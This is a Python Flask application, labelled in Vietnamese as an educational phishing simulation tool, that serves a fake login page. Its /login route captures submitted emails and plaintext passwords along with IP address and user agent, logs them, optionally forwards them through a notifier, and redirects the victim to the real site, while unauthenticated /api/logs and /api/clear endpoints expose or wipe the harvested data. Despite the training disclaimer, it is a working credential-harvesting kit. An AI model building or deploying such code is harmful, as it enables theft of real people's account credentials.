#!/usr/bin/env python3
"""
Phishing Simulation Tool - Flask Application
⚠️  CHỈ DÙNG CHO MỤC ĐÍCH GIÁO DỤC VÀ ĐÀO TẠO AN NINH MẠNG ⚠️
"""

import os
import sys
import json
import datetime
from flask import Flask, render_template, request, redirect, url_for, jsonify

# Import modules
from modules.logger import Logger
from modules.notifier import Notifier
from modules.config import Config

# Khởi tạo Flask app
app = Flask(__name__)
app.config['SECRET_KEY'] = Config.SECRET_KEY

# Khởi tạo các module
logger = Logger()
notifier = Notifier()

# Route: Trang chủ
@app.route('/')
def index():
    """Hiển thị trang đăng nhập giả mạo"""
    return render_template('index.html')

# Route: Xử lý đăng nhập
@app.route('/login', methods=['POST'])
def login():
    """Xử lý thông tin đăng nhập"""
    try:
        # Lấy dữ liệu form
        email = request.form.get('email', '').strip()
        password = request.form.get('password', '').strip()
        remember_me = request.form.get('remember', 'off') == 'on'
        
        # Lấy thông tin bổ sung
        timestamp = datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        ip_address = request.remote_addr
        user_agent = request.headers.get('User-Agent', 'Unknown')
        
        # Log thông tin
        logger.log_credential(
            email=email,
            password=password,
            ip=ip_address,
            user_agent=user_agent,
            timestamp=timestamp
        )
        
        # Gửi thông báo (nếu cấu hình)
        if Config.ENABLE_NOTIFICATIONS:
            notifier.send_notification(
                email=email,
                password=password,
                ip=ip_address,
                user_agent=user_agent
            )
        
        # Chuyển hướng đến trang thật
        return redirect(Config.REDIRECT_URL)
        
    except Exception as e:
        logger.log_error(f"Login error: {e}")
        return redirect(Config.REDIRECT_URL)

# Route: Dashboard (chỉ dành cho admin)
@app.route('/dashboard')
def dashboard():
    """Dashboard quản lý"""
    # Kiểm tra xác thực (đơn giản)
    auth_header = request.headers.get('Authorization')
    if not auth_header or auth_header != f"Bearer {Config.ADMIN_TOKEN}":
        return jsonify({'error': 'Unauthorized'}), 401
    
    # Lấy dữ liệu logs
    logs = logger.get_logs(limit=100)
    stats = logger.get_stats()
    
    return render_template(
        'dashboard.html',
        logs=logs,
        stats=stats,
        total=len(logs)
    )

# Route: API lấy logs
@app.route('/api/logs')
def api_logs():
    """API lấy logs dạng JSON"""
    limit = request.args.get('limit', 100, type=int)
    logs = logger.get_logs(limit=limit)
    return jsonify({'logs': logs, 'total': len(logs)})

# Route: API lấy thống kê
@app.route('/api/stats')
def api_stats():
    """API lấy thống kê dạng JSON"""
    stats = logger.get_stats()
    return jsonify(stats)

# Route: Xóa logs
@app.route('/api/clear', methods=['POST'])
def clear_logs():
    """Xóa logs"""
    try:
        logger.clear_logs()
        return jsonify({'success': True, 'message': 'Logs cleared'})
    except Exception as e:
        return jsonify({'success': False, 'error': str(e)}), 500

# Error handlers
@app.errorhandler(404)
def page_not_found(e):
    return render_template('404.html'), 404

@app.errorhandler(500)
def internal_server_error(e):
    return render_template('500.html'), 500

# Run application
if __name__ == '__main__':
    app.run(
        host=Config.HOST,
        port=Config.PORT,
        debug=Config.DEBUG
    )